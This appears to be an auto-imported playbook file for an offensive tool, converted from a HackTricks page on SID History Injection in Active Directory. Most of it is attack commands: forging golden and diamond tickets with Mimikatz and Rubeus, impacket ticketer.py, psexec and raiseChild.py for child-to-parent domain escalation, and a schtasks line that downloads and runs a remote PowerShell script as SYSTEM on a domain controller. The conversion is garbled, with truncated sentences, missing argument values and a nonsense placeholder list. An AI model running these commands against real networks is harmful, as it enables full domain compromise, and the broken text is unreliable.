---
id: challenge-imported-html-a1f50e
name: Imported HTML (59f663)
description: The focus of the SID History Injection Attack is aiding user migration between domains while ensuring continued access to resources from the former domain. This is accomplished by incorporating the user's previous Security Identifier (SID) into the SID History of their new account. Notably, this process can be manipulated to grant unauthorized access by adding the SID of a high-privilege group (such as Enterprise Admins or Domain Admins) from the parent domain to the SID History. This exploitation confers access to all resources within the parent domain. Two methods exist for executing this at
category: misc
triggers: [imported html, general, unknown, imported, html]
tools: [file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-7327f6d2e923
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [impacket]
---
# Imported HTML

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-7327f6d2e923.json` (`TECH-0751A93FA68F637D`)
**Source validation:** `imported`

## When to use

- Imported HTML
- general
- Unknown

## Steps

### 1. SID History Injection Attack

The focus of the SID History Injection Attack is aiding user migration between domains while ensuring continued access to resources from the former domain. This is accomplished by incorporating the user's previous Security Identifier (SID) into the SID History of their new account. Notably, this process can be manipulated to grant unauthorized access by adding the SID of a high-privilege group (such as Enterprise Admins or Domain Admins) from the parent domain to the SID History. This exploitati

```bash
Get-DomainGroup -Identity "Domain Admins" -Domain parent.io -Properties ObjectSid
```

### 2. Golden Ticket (Mimikatz) with KRBTGT-AES256

{% code overflow="wrap" %} For more info about golden tickets check: {% content-ref url="golden-ticket.md" %} golden-ticket.md {% endcontent-ref %}

```bash
mimikatz.exe "kerberos::golden /user:Administrator /domain:

/sid:

/sids:

/aes256:

/startoffset:-10 /endin:600 /renewmax:10080 /ticket:ticket.kirbi" "exit"

/user is the username to impersonate (could be anything)
/domain is the current domain.
/sid is the current domain SID.
/sids is the SID of the target group to add ourselves to.
/aes256 is the AES256 key of the current domain's krbtgt account.
--> You could also use /krbtgt:

instead of the "/aes256" option
/startoffset sets the start time of the ticket to 10 mins before the current time.
/endin sets the expiry date for the ticket to 60 mins.
/renewmax sets how long the ticket can be valid for if renewed.

# The previous command will generate a file called ticket.kirbi
# Just loading you can perform a dcsync attack agains the domain
```

### 3. Diamond Ticket (Rubeus + KRBTGT-AES256)

{% code overflow="wrap" %} For more info about diamond tickets check: {% content-ref url="diamond-ticket.md" %} diamond-ticket.md {% endcontent-ref %} {% code overflow="wrap" %} Escalate to DA of root or Enterprise admin using the KRBTGT hash of the compromised domain: {% code overflow="wrap" %} With the acquired permissions from the attack you can execute for example a DCSync attack in the new domain: {% content-ref url="dcsync.md" %} dcsync.md {% endcontent-ref %}

```bash
# Use the /sids param
Rubeus.exe diamond /tgtdeleg /ticketuser:Administrator /ticketuserid:500 /groups:512 /sids:S-1-5-21-378720957-2217973887-3501892633-512 /krbkey:390b2fdb13cc820d73ecf2dadddd4c9d76425d4c2156b89ac551efb9d591a8aa /nowrap

# Or a ptt with a golden ticket
Rubeus.exe golden /rc4:

/domain:

/sid:

/sids:

-519 /user:Administrator /ptt

# You can use "Administrator" as username or any other string
```

### 4. Diamond Ticket (Rubeus + KRBTGT-AES256) (command 2)

{% code overflow="wrap" %} For more info about diamond tickets check: {% content-ref url="diamond-ticket.md" %} diamond-ticket.md {% endcontent-ref %} {% code overflow="wrap" %} Escalate to DA of root or Enterprise admin using the KRBTGT hash of the compromised domain: {% code overflow="wrap" %} With the acquired permissions from the attack you can execute for example a DCSync attack in the new domain: {% content-ref url="dcsync.md" %} dcsync.md {% endcontent-ref %}

```bash
.\asktgs.exe C:\AD\Tools\kekeo_old\trust_tkt.kirbi CIFS/mcorp-dc.moneycorp.local
.\kirbikator.exe lsa .\CIFS.mcorpdc.moneycorp.local.kirbi
ls \\mcorp-dc.moneycorp.local\c$
```

### 5. Diamond Ticket (Rubeus + KRBTGT-AES256) (command 3)

{% code overflow="wrap" %} For more info about diamond tickets check: {% content-ref url="diamond-ticket.md" %} diamond-ticket.md {% endcontent-ref %} {% code overflow="wrap" %} Escalate to DA of root or Enterprise admin using the KRBTGT hash of the compromised domain: {% code overflow="wrap" %} With the acquired permissions from the attack you can execute for example a DCSync attack in the new domain: {% content-ref url="dcsync.md" %} dcsync.md {% endcontent-ref %}

```bash
Invoke-Mimikatz -Command '"kerberos::golden /user:Administrator /domain:dollarcorp.moneycorp.local /sid:S-1-5-211874506631-3219952063-538504511 /sids:S-1-5-21-280534878-1496970234700767426-519 /krbtgt:ff46a9d8bd66c6efd77603da26796f35 /ticket:C:\AD\Tools\krbtgt_tkt.kirbi"'

Invoke-Mimikatz -Command '"kerberos::ptt C:\AD\Tools\krbtgt_tkt.kirbi"'

gwmi -class win32_operatingsystem -ComputerName mcorpdc.moneycorp.local

schtasks /create /S mcorp-dc.moneycorp.local /SC Weekely /RU "NT Authority\SYSTEM" /TN "STCheck114" /TR "powershell.exe -c 'iex (New-Object Net.WebClient).DownloadString(''http://{target_ip}:8080/pc.ps1''')'"

schtasks /Run /S mcorp-dc.moneycorp.local /TN "STCheck114"
```

### 6. Manual with [ticketer.py](https://github.com/SecureAuthCorp/impacket/blob/master/examples/ticketer.py)

{% code overflow="wrap" %}

```bash
# This is for an attack from child to root domain
# Get child domain SID
lookupsid.py

/username@{target_ip} | grep "Domain SID"
# Get root domain SID
lookupsid.py

/username@{target_ip} | grep -B20 "Enterprise Admins" | grep "Domain SID"

# Generate golden ticket
ticketer.py -nthash

-domain

-domain-sid

-extra-sid

Administrator

# NOTE THAT THE USERNAME ADMINISTRATOR COULD BE ACTUALLY ANYTHING
# JUST USE THE SAME USERNAME IN THE NEXT STEPS

# Load ticket
export KRB5CCNAME=hacker.ccache

# psexec in domain controller of root
psexec.py

/Administrator@dc.root.local -k -no-pass -target-ip {target_ip}
```

### 7. Automatic using [raiseChild.py](https://github.com/SecureAuthCorp/impacket/blob/master/examples/raiseChild.py)

This is an Impacket script which will automate escalating from child to parent domain. The script needs: Target domain controller Creds for an admin user in the child domain The flow is: Obtains the SID for the Enterprise Admins group of the parent domain Retrieves the hash for the KRBTGT account in the child domain Creates a Golden Ticket Logs into the parent domain Retrieves credentials for the Administrator account in the parent domain If the target-exec switch is specified, it authenticates

```bash
raiseChild.py -target-exec {target_ip}

/username
```

## Placeholders to review

`SID`, `AES256`, `CIFS`, `SYSTEM`, `B20`, `NOTE`, `THAT`, `THE`, `USERNAME`, `ADMINISTRATOR`, `COULD`, `ACTUALLY`, `ANYTHING`, `JUST`, `USE`, `SAME`, `NEXT`, `STEPS`, `KRB5CCNAME`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
